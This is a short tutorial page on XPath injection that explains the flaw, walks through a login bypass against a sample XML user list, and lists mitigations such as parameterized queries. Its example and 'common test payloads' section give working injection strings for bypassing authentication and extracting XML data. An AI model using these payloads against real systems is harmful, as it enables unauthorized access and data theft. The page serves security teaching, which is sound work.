[Home](../README.md) / [All topics](README.md) / Injection

# XPath injection

| At a glance | |
|---|---|
| **What it means** | Like SQL injection, but against data stored in XML. |
| **What can go wrong** | Someone logs in without a valid password and reads the XML data. |
| **Best fix** | Use parameterized XPath queries if your library supports them. |

**Go to:** [What it is](#what-it-is) · [Impact](#impact) · [Example](#example) · [Common test payloads](#common-test-payloads) · [Mitigation](#mitigation)

## What it is

XPath is a language for finding items in an XML document. Think of it as SQL for XML trees. If user input goes into an XPath query without checks, an attacker can change the query.

## Impact

- Login without a valid password.
- The whole XML document read, piece by piece.
- XPath has no user permissions, so nothing inside the document is off limits.

## Example

The user list:

```xml
<users>
  <user><username>jeremy</username><password>cheesecake</password></user>
  <user><username>jessamy</username><password>tiramisu</password></user>
</users>
```

The login query:

```text
/users/user[username/text()='<USERNAME>' and password/text()='<PASSWORD>']
```

### Attack steps

1. A normal login checks both values:

```text
/users/user[username/text()='jeremy' and password/text()='cheesecake']
```

2. The attacker enters `jeremy' or '1'='1` as the username and leaves the password empty:

```text
/users/user[username/text()='jeremy' or '1'='1' and password/text()='']
```

3. `and` is evaluated before `or`, so the query matches `jeremy` without the password.

## Common test payloads

```text
' or '1'='1
' or ''='
'] | //user/*
'] | //user/*[contains(text(),'admin')]
```

## Mitigation

- Use parameterized XPath queries if your library supports them.
- Otherwise, allow only expected characters, such as letters and digits, and reject quotes.
- Never store plain-text passwords in XML files.
- Show users general error messages.

---

Previous: [XML injection and XXE](12-xml-injection-xxe.md) | Next: [LDAP injection](14-ldap-injection.md)
